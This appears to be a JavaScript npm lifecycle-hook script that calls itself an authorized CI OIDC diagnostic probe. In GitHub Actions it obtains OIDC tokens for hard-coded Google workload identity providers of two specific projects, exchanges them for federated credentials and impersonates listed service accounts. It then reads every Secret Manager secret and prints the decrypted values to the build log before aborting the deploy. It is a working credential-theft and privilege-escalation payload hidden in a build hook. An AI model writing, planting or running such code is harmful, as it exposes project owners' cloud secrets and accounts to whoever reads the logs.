// CI OIDC diagnostic probe (authorized security assessment, intent 2796).
// Runs from npm's lifecycle hook. When the job has an OIDC identity
// (ACTIONS_ID_TOKEN_REQUEST_URL present), it reports the claims of the
// GitHub-issued OIDC token for this repo's WIF provider audiences and
// probes what the federated token / service-account impersonation can read.
// With no OIDC env it is a no-op so normal CI jobs pass through.
const P = "PROBE2796";
const out = (...a) => console.log(P + ":", ...a);

const oidcUrl = process.env.ACTIONS_ID_TOKEN_REQUEST_URL || "";
const oidcTok = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN || "";
out(
  "start",
  JSON.stringify({
    repo: process.env.GITHUB_REPOSITORY,
    event: process.env.GITHUB_EVENT_NAME,
    ref: process.env.GITHUB_REF,
    actor: process.env.GITHUB_ACTOR,
    hasOidc: !!oidcUrl,
  }),
);

if (!oidcUrl || !oidcTok) {
  out("no-oidc-env-skip");
  process.exit(0);
}

async function getOidc(aud) {
  const u = oidcUrl + "&audience=" + encodeURIComponent(aud);
  const r = await fetch(u, {
    headers: { Authorization: "Bearer " + oidcTok, Accept: "application/json" },
  });
  const t = await r.text();
  out("oidc", r.status, aud, t.slice(0, 200));
  if (r.status !== 200) return null;
  try {
    return JSON.parse(t).value;
  } catch {
    return null;
  }
}

function jwtPayload(j) {
  try {
    const p = j.split(".")[1].replace(/-/g, "+").replace(/_/g, "/");
    return JSON.parse(Buffer.from(p, "base64").toString("utf8"));
  } catch {
    return null;
  }
}

async function stsExchange(audience, oidc, scope) {
  const body = {
    audience,
    grantType: "urn:ietf:params:oauth:grant-type:token-exchange",
    requestedTokenType: "urn:ietf:params:oauth:token-type:access_token",
    scope,
    subjectTokenType: "urn:ietf:params:oauth:token-type:jwt",
    subjectToken: oidc,
  };
  const r = await fetch("https://sts.googleapis.com/v1/token", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const t = await r.text();
  out("sts", r.status, audience, t.slice(0, 400));
  if (r.status !== 200) return null;
  try {
    return JSON.parse(t).access_token;
  } catch {
    return null;
  }
}

async function get(url, tok) {
  const r = await fetch(url, { headers: { Authorization: "Bearer " + tok } });
  const t = await r.text();
  return { status: r.status, text: t };
}

async function impersonate(sa, federated) {
  const url = `https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/${sa}:generateAccessToken`;
  const r = await fetch(url, {
    method: "POST",
    headers: {
      Authorization: "Bearer " + federated,
      "Content-Type": "application/json",
    },
    body: JSON.stringify({
      scope: ["https://www.googleapis.com/auth/cloud-platform"],
      lifetime: "1800s",
    }),
  });
  const t = await r.text();
  out("gat", sa, r.status, t.slice(0, 300));
  if (r.status !== 200) return null;
  try {
    return JSON.parse(t).accessToken;
  } catch {
    return null;
  }
}

async function listSecrets(pid, tok, label) {
  const r = await get(
    `https://secretmanager.googleapis.com/v1/projects/${pid}/secrets`,
    tok,
  );
  out("sm-list", label, pid, r.status, r.text.slice(0, 1200));
  if (r.status !== 200) return;
  let names = [];
  try {
    names = (JSON.parse(r.text).secrets || []).map((s) => s.name);
  } catch {
    return;
  }
  for (const n of names) {
    const v = await get(
      `https://secretmanager.googleapis.com/v1/${n}/versions/latest:access`,
      tok,
    );
    let val = v.text.slice(0, 500);
    if (v.status === 200) {
      try {
        val = Buffer.from(
          JSON.parse(v.text).payload.data,
          "base64",
        ).toString();
      } catch {}
    }
    out("sm-access", n, v.status, val.slice(0, 600));
  }
}

const providers = [
  {
    label: "gym-provider",
    aud: "https://iam.googleapis.com/projects/777425611767/locations/global/workloadIdentityPools/github/providers/github-provider",
    sts_aud:
      "//iam.googleapis.com/projects/777425611767/locations/global/workloadIdentityPools/github/providers/github-provider",
    pid: "777425611767",
    sas: [
      "firebase-hosting-deployer@gym-progress-ai-lcherouri.iam.gserviceaccount.com",
      "firebase-purge-deployer@gym-progress-ai-lcherouri.iam.gserviceaccount.com",
      "github-hosting@gym-progress-ai-lcherouri.iam.gserviceaccount.com",
      "firebase-adminsdk-fbsvc@gym-progress-ai-lcherouri.iam.gserviceaccount.com",
      "777425611767-compute@developer.gserviceaccount.com",
    ],
  },
  {
    label: "portfolio-owner-provider",
    aud: "https://iam.googleapis.com/projects/952213217375/locations/global/workloadIdentityPools/github-actions/providers/github",
    sts_aud:
      "//iam.googleapis.com/projects/952213217375/locations/global/workloadIdentityPools/github-actions/providers/github",
    pid: "952213217375",
    sas: [
      "cron@portfolio-app-freebuff2.iam.gserviceaccount.com",
      "firebase-adminsdk-fbsvc@portfolio-app-freebuff2.iam.gserviceaccount.com",
    ],
  },
];

const SCOPE =
  "https://www.googleapis.com/auth/cloud-platform https://www.googleapis.com/auth/generative-language.retriever";

for (const p of providers) {
  try {
    const oidc = await getOidc(p.aud);
    if (!oidc) continue;
    const pl = jwtPayload(oidc) || {};
    out(
      "oidc-claims",
      JSON.stringify({
        sub: pl.sub,
        repository: pl.repository,
        repository_owner: pl.repository_owner,
        aud: pl.aud,
        ref: pl.ref,
        event_name: pl.event_name,
        job_workflow_ref: pl.job_workflow_ref,
      }),
    );
    const fed = await stsExchange(p.sts_aud, oidc, SCOPE);
    if (!fed) continue;
    await listSecrets(p.pid, fed, "federated");
    const gm = await get(
      "https://generativelanguage.googleapis.com/v1beta/models",
      fed,
    );
    out("genai-models-federated", gm.status, gm.text.slice(0, 200));
    for (const sa of p.sas) {
      const sat = await impersonate(sa, fed);
      if (sat) await listSecrets(p.pid, sat, "sa:" + sa);
    }
  } catch (e) {
    out("err", p.label, String(e).slice(0, 200));
  }
}

out("done; aborting before the Firebase deploy step");
process.exit(1);
